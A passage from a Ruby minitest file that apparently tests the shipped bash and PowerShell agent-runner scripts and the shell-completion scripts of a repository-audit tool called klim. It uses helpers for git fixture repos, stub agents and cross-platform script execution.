    assert_includes out, "TODO upper"
    assert_includes out, "FIXME hidden"
    refute_includes out, "HACK ignored"

    # Exclusion is case-sensitive: a differently-cased directory must be scanned.
    case_repo = create_probe_repo("case-exclusion-repo")
    FileUtils.mkdir_p(File.join(case_repo, "Node_Modules"))
    File.write(File.join(case_repo, "Node_Modules", "case_variant_TODO.txt"), "# HACK case variant\n")
    case_env = env.merge("AUDIT_REPO_DIR" => case_repo)
    out, err, status = run_bash_script("bin/default_agent_runner.sh", case_env)
    assert_predicate status, :success?, "POSIX case-sensitive exclusion: #{err}"
    assert_includes out, "HACK case variant"

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "PS scan: #{err}"
    assert_includes out, ".hidden_big.bin"
    refute_includes out, "big4.bin"
    refute_includes out, "deep_big.bin"
    refute_includes out, "todo lower"
    assert_includes out, "TODO upper"
    assert_includes out, "FIXME hidden"
    refute_includes out, "HACK ignored"

    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", case_env)
    assert_predicate status, :success?, "PS case-sensitive exclusion: #{err}"
    assert_includes out, "HACK case variant"

    src = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    assert_includes src, "-Force -Recurse -Depth 3"
    assert_includes src, "-CaseSensitive"
    assert_includes src, "$ExcludedScanDirs -ccontains $child.Name"
  end

  def test_powershell_51_native_stderr_does_not_terminate
    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    src = File.read(File.expand_path("../bin/default_agent_runner.ps1", __dir__))
    refute_includes src, "2>$null"
    assert_includes src, "RedirectStandardError"
    assert_includes src, "Win32Exception"
    assert_includes src, "ConvertTo-NativeArgument"

    plain_dir = File.join(@tmp_dir, "plain-non-git")
    FileUtils.mkdir_p(plain_dir)
    env = { "AUDIT_DRY_RUN" => "1", "AUDIT_AGENT_BIN" => "echo", "AUDIT_AGENT_TYPE" => "custom",
            "AUDIT_REPO_DIR" => plain_dir }
    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "non-git dir must not terminate on git stderr: #{err}"
    assert_includes out, "(not a git repository)"

    unborn = create_probe_repo("ps51-unborn", commit: false)
    out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env.merge("AUDIT_REPO_DIR" => unborn))
    assert_predicate status, :success?, "unborn repo must not terminate on git stderr: #{err}"
    assert_includes out, "(no commits)"
  end

  def test_shipped_scripts_clean_up_inert_hooks_dir_before_exec
    stub_bin, stub_out = write_native_stub_agent
    hooks_tmp = File.join(@tmp_dir, "hooks-tmp")
    FileUtils.mkdir_p(hooks_tmp)
    env = {
      "AUDIT_AGENT_TYPE" => "custom",
      "AUDIT_AGENT_BIN" => stub_bin,
      "AUDIT_REPO_DIR" => @repo_dir,
      "AUDIT_PROMPT" => "probe",
      "STUB_ARGV_FILE" => stub_out,
      "TMPDIR" => hooks_tmp,
      "TMP" => hooks_tmp,
      "TEMP" => hooks_tmp
    }

    %w[bin/default_agent_runner.sh examples/sample_file_audit.sh].each do |script|
      FileUtils.rm_f(stub_out)
      _out, err, status = run_bash_script(script, env)
      assert_predicate status, :success?, "#{script} agent exec: #{err}"
      assert_path_exists stub_out
      assert_empty Dir.glob(File.join(hooks_tmp, "klim-inert-hooks-*")),
                   "#{script} leaked the inert hooks dir on exec"
    end

    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless powershell_test_bin

    FileUtils.rm_f(stub_out)
    _out, err, status = run_powershell_script("bin/default_agent_runner.ps1", env)
    assert_predicate status, :success?, "PS agent exec: #{err}"
    assert_path_exists stub_out
    assert_empty Dir.glob(File.join(hooks_tmp, "klim-inert-hooks-*")),
                 "PS script leaked the inert hooks dir"
  end

  # --- Harness for shipped-script hardening tests ---

  def find_test_tool(name)
    names = Gem.win_platform? ? [name, "#{name}.exe", "#{name}.cmd", "#{name}.bat"] : [name]
    ENV.fetch("PATH", "").split(File::PATH_SEPARATOR).each do |dir|
      names.each do |file|
        candidate = File.join(dir, file)
        return candidate if File.executable?(candidate)
      end
    end
    nil
  end

  def bash_test_bin
    return @bash_test_bin if defined?(@bash_test_bin)

    candidates = []
    ENV.fetch("PATH", "").split(File::PATH_SEPARATOR).each do |dir|
      %w[bash bash.exe].each do |name|
        candidate = File.join(dir, name)
        candidates << candidate if File.executable?(candidate)
      end
    end
    unames = candidates.to_h do |candidate|
      out, _unused_err, status = Open3.capture3(candidate, "-c", "uname -s")
      [candidate, status.success? ? out.strip : ""]
    end
    # Prefer MSYS/Git Bash (propagates env and accepts Windows paths); WSL
    # bash is a fallback and needs POSIX path translation.
    @bash_test_bin = unames.find { |_bin, os| os.match?(/MSYS|MINGW|CYGWIN/) }&.first ||
                     unames.find { |_bin, os| os == "Linux" }&.first
  end

  def bash_flavor
    @bash_flavor ||= begin
      out, _err, status = Open3.capture3(bash_test_bin, "-c", "uname -s")
      status.success? ? out.strip : ""
    end
  end

  def wsl_bash?
    bash_flavor == "Linux"
  end

  def msys_bash?
    bash_flavor.match?(/MSYS|MINGW|CYGWIN/)
  end

  def bash_path(path)
    text = path.to_s.tr("\\", "/")
    return text unless wsl_bash? && (match = text.match(%r{\A([A-Za-z]):/}))

    "/mnt/#{match[1].downcase}/#{match.post_match}"
  end

  # Windows git checkouts with core.autocrlf=true materialise CRLF .sh files;
  # bash rejects CRLF line endings, so execute an LF-normalized copy through a
  # generated driver that exports the test env (WSL's bash.exe launcher drops
  # custom env blocks passed to CreateProcess).
  def run_bash_script(rel_path, env = {}, chdir: @repo_dir)
    bin = bash_test_bin
    skip "bash is required to test shipped scripts" unless bin

    source = File.expand_path("../#{rel_path}", __dir__)
    normalized = File.join(@tmp_dir, "#{File.basename(rel_path, ".sh")}.lf.sh")
    File.binwrite(normalized, File.binread(source).gsub("\r\n", "\n"))

    lines = ["#!/usr/bin/env bash"]
    lines << "export KLIM_TEST_SCRIPT='#{normalized.gsub("'", "'\\\\''")}'" if msys_bash?
    env.each do |key, value|
      val = wsl_bash? && value.is_a?(String) && value.match?(%r{\A[A-Za-z]:[\\/]}) ? bash_path(value) : value
      lines << "export #{key}='#{val.to_s.gsub("'", "'\\\\''")}'"
    end
    script_setup = if msys_bash?
                     <<~'SH'
                       # Prefer MSYS coreutils over Windows find.exe and keep
                       # POSIX-style test arguments intact for native stubs.
                       export PATH="/usr/bin:$PATH"
                       export MSYS2_ARG_CONV_EXCL='*'
                       for klim_var in AUDIT_REPO_DIR AUDIT_AGENT_BIN AUDIT_AGY_BIN STUB_ARGV_FILE CDPATH; do
                         klim_val="${!klim_var:-}"
                         case "$klim_val" in
                           [A-Za-z]:[\\/]*) export "$klim_var=$(cygpath -u "$klim_val")" ;;
                         esac
                       done
                       klim_script="$(cygpath -u "$KLIM_TEST_SCRIPT")"
                     SH
                   else
                     "klim_script=#{Shellwords.escape(bash_path(normalized))}"
                   end
    lines << script_setup
    lines << 'source "$klim_script" "$@"'
    driver = File.join(@tmp_dir, "bash-driver-#{File.basename(rel_path, ".sh")}.sh")
    File.binwrite(driver, "#{lines.join("\n")}\n")

    Open3.capture3(bin, driver, chdir: chdir)
  end

  def powershell_test_bin
    @powershell_test_bin ||= if Gem.win_platform?
                               find_test_tool("powershell.exe") || find_test_tool("pwsh")
                             else
                               find_test_tool("pwsh")
                             end
  end

  def run_powershell_script(rel_path, env = {}, chdir: @repo_dir)
    bin = powershell_test_bin
    skip "powershell.exe or pwsh is required to test shipped Windows scripts" unless bin

    script = File.expand_path("../#{rel_path}", __dir__)
    Open3.capture3(env, bin, "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File", script, chdir: chdir)
  end

  def create_probe_repo(name, bare: false, detached: false, commit: true)
    dir = File.join(@tmp_dir, name)
    FileUtils.mkdir_p(dir)
    return dir if bare && Open3.capture3("git", "init", "--bare", "-q", chdir: dir)[2].success?

    Open3.capture3("git", "init", "-q", chdir: dir)
    Open3.capture3("git", "config", "user.email", "test@example.local", chdir: dir)
    Open3.capture3("git", "config", "user.name", "Test User", chdir: dir)
    if commit
      File.write(File.join(dir, "a.txt"), "hello\n")
      Open3.capture3("git", "add", "a.txt", chdir: dir)
      Open3.capture3("git", "commit", "-qm", "Initial commit", chdir: dir)
      Open3.capture3("git", "checkout", "-q", "--detach", "HEAD", chdir: dir) if detached
    end
    dir
  end

  private

  # Parses a PowerShell script with the host's pwsh/powershell binary using
  # -File (which populates $args reliably on Windows, unlike -Command <script>
  # arg). Skips cleanly on hosts without PowerShell.
  def assert_powershell_syntax(content, shell: nil)
    shell ||= AuditManager::AgentRegistry.resolve_binary("pwsh") || AuditManager::AgentRegistry.resolve_binary("powershell")
    skip "pwsh is required to parse generated PowerShell templates" unless shell

    Dir.mktmpdir("klim-pwsh-syntax-") do |dir|
      script_path = File.join(dir, "template.ps1")
      parser_path = File.join(dir, "parse.ps1")
      File.write(script_path, content)
      File.write(parser_path, <<~PS1)
        $errors = $null
        [void][System.Management.Automation.Language.Parser]::ParseFile($args[0], [ref]$null, [ref]$errors)
        if ($errors.Count -gt 0) {
          $errors | ForEach-Object { [Console]::Error.WriteLine($_.Message) }
          exit 1
        }
      PS1
      _out, err, status = Open3.capture3(shell, "-NoProfile", "-NonInteractive", "-File", parser_path, script_path)
      assert_predicate status, :success?, "PowerShell parser rejected template: #{err}"
    end
  end

  # Switches Rack::Test to an isolated Sinatra subclass so probe routes never
  # mutate the shared DashboardApp route table.
  def use_probe_app(&)
    @probe_app = Class.new(AuditManager::DashboardApp)
    @probe_app.set :raise_errors, false
    @probe_app.class_eval(&)
    @_rack_test_sessions = nil
    @_rack_test_current_session = nil
    header "Origin", "http://127.0.0.1"
  end

  # Runs a node harness against real snippets extracted from public/app.js and
  # returns its JSON stdout. Keeps browser-logic regressions testable without
  # adding a JS test framework dependency.
  def run_node_harness(harness_js, *args)
    path_dirs = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR)
    node_available = path_dirs.any? do |dir|
      %w[node node.exe node.cmd].any? { |name| File.executable?(File.join(dir, name)) }
    end
    skip "node is required to test public/app.js behavior" unless node_available

    Dir.mktmpdir("klim-js-harness-") do |dir|
      harness_path = File.join(dir, "harness.js")
      File.write(harness_path, harness_js)
      out, err, status = Open3.capture3("node", harness_path, *args)
      assert_predicate status, :success?, "node harness failed: #{err}"
      JSON.parse(out)
    end
  end

  # Native console stub avoids MSYS shebang path mangling and cmd.exe's
  # newline truncation, so argv arrives verbatim on both bash and PowerShell.
  def write_native_stub_agent
    stub_out = File.join(@tmp_dir, "native-stub-argv.bin")
    unless Gem.win_platform?
      stub_bin = File.join(@tmp_dir, "stub-agent.sh")
      File.binwrite(stub_bin, "#!/usr/bin/env bash\nprintf '%s\\000' \"$@\" > \"$STUB_ARGV_FILE\"\n")
      File.chmod(0o755, stub_bin)
      return [stub_bin, stub_out]
    end

    stub_exe = File.join(@tmp_dir, "argv-stub.exe")
    build_script = File.join(@tmp_dir, "build-argv-stub.ps1")
    File.binwrite(build_script, <<~PS1)
      $src = @'
      using System;
      using System.IO;
      public class KlimArgvStub {
        public static int Main(string[] args) {
          File.WriteAllBytes(Environment.GetEnvironmentVariable("STUB_ARGV_FILE"),
            System.Text.Encoding.UTF8.GetBytes(string.Join("\\0", args)));
          return 0;
        }
      }
      '@
      Add-Type -TypeDefinition $src -OutputAssembly '#{stub_exe.tr("\\", "/")}' -OutputType ConsoleApplication
    PS1
    _out, err, status = Open3.capture3(powershell_test_bin, "-NoProfile", "-NonInteractive",
                                       "-ExecutionPolicy", "Bypass", "-File", build_script)
    assert_predicate status, :success?, "failed to compile argv stub: #{err}"
    [stub_exe, stub_out]
  end

  def init_temp_git_repo(dir)
    # Host git config (commit.gpgsign, global core.hooksPath, ...) must never
    # break fixture commits. Isolate system/global config and point hooks at an
    # empty directory inside .git/ (no /dev/null so this works on Windows).
    git_env = {
      "GIT_CONFIG_NOSYSTEM" => "1",
      "GIT_CONFIG_GLOBAL" => File.join(dir, ".empty-gitconfig"),
      "GIT_AUTHOR_NAME" => "Test User",
      "GIT_AUTHOR_EMAIL" => "test@example.local",
      "GIT_COMMITTER_NAME" => "Test User",
      "GIT_COMMITTER_EMAIL" => "test@example.local"
    }
    git = lambda do |*args|
      out, err, status = Open3.capture3(git_env, "git", *args, chdir: dir)
      raise "fixture git #{args.join(" ")} failed in #{dir}: #{err.strip}" unless status.success?

      out
    end

    hooks_dir = File.join(dir, ".git", "inert-hooks")
    git.call("init")
    FileUtils.mkdir_p(hooks_dir)
    inert_flags = ["-c", "commit.gpgSign=false", "-c", "core.hooksPath=#{File.expand_path(hooks_dir)}"]
    git.call(*inert_flags, "config", "user.email", "test@example.local")
    git.call(*inert_flags, "config", "user.name", "Test User")
    File.write(File.join(dir, "README.md"), "# Temp Repo\n")
    git.call(*inert_flags, "add", "README.md")
    git.call(*inert_flags, "commit", "-m", "Initial commit")
  end

  def write_worktree_manifest(name, job_id:, repo_dir:)
    entry = File.join(@config.worktrees_dir, name)
    path = File.join(@config.worktree_meta_dir, "#{name}.json")
    AuditManager::AtomicFile.write_json(path, {
                                          "worktree_dir" => entry,
                                          "job_id" => job_id,
                                          "branch" => "klim/#{job_id}/20261222-120000-abcd",
                                          "repo_dir" => repo_dir,
                                          "timestamp_tag" => "20261222-120000",
                                          "created_at" => "2026-12-22T12:00:00Z"
                                        })
    path
  end

  def bash_completion_candidates(script, words)
    quoted = words.map { |word| "'#{word}'" }.join(" ")
    harness = <<~BASH
      klim() {
        case "$2" in
          jobs) printf 'j1\\nj2\\n' ;;
          agents) printf 'agy\\nclaude\\n' ;;
          prompts) printf 'p1\\n' ;;
          sources) printf 'prompt\\ninline\\nfile\\n' ;;
          statuses) printf 'ok\\nerror\\n' ;;
        esac
      }
      eval "COMP_WORDS=(#{quoted})"
      COMP_CWORD=#{words.length - 1}
      _klim_completions
      printf '%s\\n' "${COMPREPLY[@]}"
    BASH
    out, err, status = Open3.capture3("bash", "-s", stdin_data: "#{script.gsub("\r\n", "\n")}\n#{harness}")
    assert_predicate status, :success?, "bash completion harness failed: #{err}"
    out.lines.map(&:strip).reject(&:empty?)
  end

  def pwsh_completion_available?
    return @pwsh_available unless @pwsh_available.nil?

    @pwsh_available = system("pwsh", "--version", out: File::NULL, err: File::NULL)
  end

  def pwsh_completion_candidates(script, lines)
    script_path = File.join(@tmp_dir, "klim-completion.pwsh")
    harness_path = File.join(@tmp_dir, "pwsh-completion-harness.ps1")
    File.write(script_path, script)
    File.write(harness_path, <<~PWSH)
      param($scriptPath)
      function Register-ArgumentCompleter {
          param([switch]$Native, $CommandName, $ScriptBlock)
          $global:__klimCompleter = $ScriptBlock
      }
      function klim {
          param($cmd, $topic)
          switch ($topic) {
              'jobs' { 'j1'; 'j2' }
              'agents' { 'agy'; 'claude' }
              'prompts' { 'p1' }
              'sources' { 'prompt'; 'inline'; 'file' }
              'statuses' { 'ok'; 'error' }
          }
      }
      Invoke-Expression (Get-Content -Raw $scriptPath)
      foreach ($line in $args) {
          $ast = [System.Management.Automation.Language.Parser]::ParseInput($line, [ref]$null, [ref]$null)
          $cmdAst = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true)
          $results = & $global:__klimCompleter '' $cmdAst $line.Length
          Write-Output '__KLIM_CASE__'
          $results | ForEach-Object { $_.CompletionText }
      }
    PWSH
    out, err, status = Open3.capture3("pwsh", "-NoProfile", "-File", harness_path, script_path, *lines)
    assert_predicate status, :success?, "pwsh completion harness failed: #{err}"
    chunks = out.split("__KLIM_CASE__").drop(1).map { |chunk| chunk.lines.map(&:strip).reject(&:empty?) }
    assert_equal lines.length, chunks.length, "Unexpected pwsh harness output: #{out}"
    lines.zip(chunks).to_h
  end

  def zsh_completion_available?
    return @zsh_available unless @zsh_available.nil?

    @zsh_available = system("zsh", "--version", out: File::NULL, err: File::NULL)
  end

  def zsh_completion_behavior(script, words)
    script_path = File.join(@tmp_dir, "klim-completion.zsh")
    File.write(script_path, script.gsub("\r\n", "\n"))
    harness = <<~ZSH
      compdef() { : }
      _describe() { printf 'DESCRIBE:%s:%s\\n' "$1" "${(P)2}"; }
      _arguments() { printf 'ARGUMENTS:%s\\n' "$*"; }
      klim() { :; }
      source '#{script_path}'
      words=(#{words.map { |word| "'#{word}'" }.join(" ")})
      CURRENT=${#words}
      _klim
    ZSH
    out, err, status = Open3.capture3("zsh", "-c", harness.gsub("\r\n", "\n"))
    assert_predicate status, :success?, "zsh completion harness failed: #{err}"
    out.lines.map(&:strip).reject(&:empty?)
  end

  def fish_completion_available?
    return @fish_available unless @fish_available.nil?

    @fish_available = system("fish", "--version", out: File::NULL, err: File::NULL)
  end

  def fish_completion_candidates(script, command_line)
    script_path = File.join(@tmp_dir, "klim-completion.fish")
    File.write(script_path, script.gsub("\r\n", "\n"))
    harness = <<~FISH
      function klim
          switch "$2"
              case jobs
                  printf 'j1\\nj2\\n'
              case agents
                  printf 'agy\\nclaude\\n'
              case prompts
                  printf 'p1\\n'
              case sources
                  printf 'prompt\\ninline\\nfile\\n'
              case statuses
                  printf 'ok\\nerror\\n'
          end
      end
      source '#{script_path}'
      complete -C '#{command_line}'
    FISH
    out, err, status = Open3.capture3("fish", "-c", harness.gsub("\r\n", "\n"))
    assert_predicate status, :success?, "fish completion harness failed: #{err}"
    out.lines.map { |line| line.split("\t").first.strip }.reject(&:empty?)
  end
end
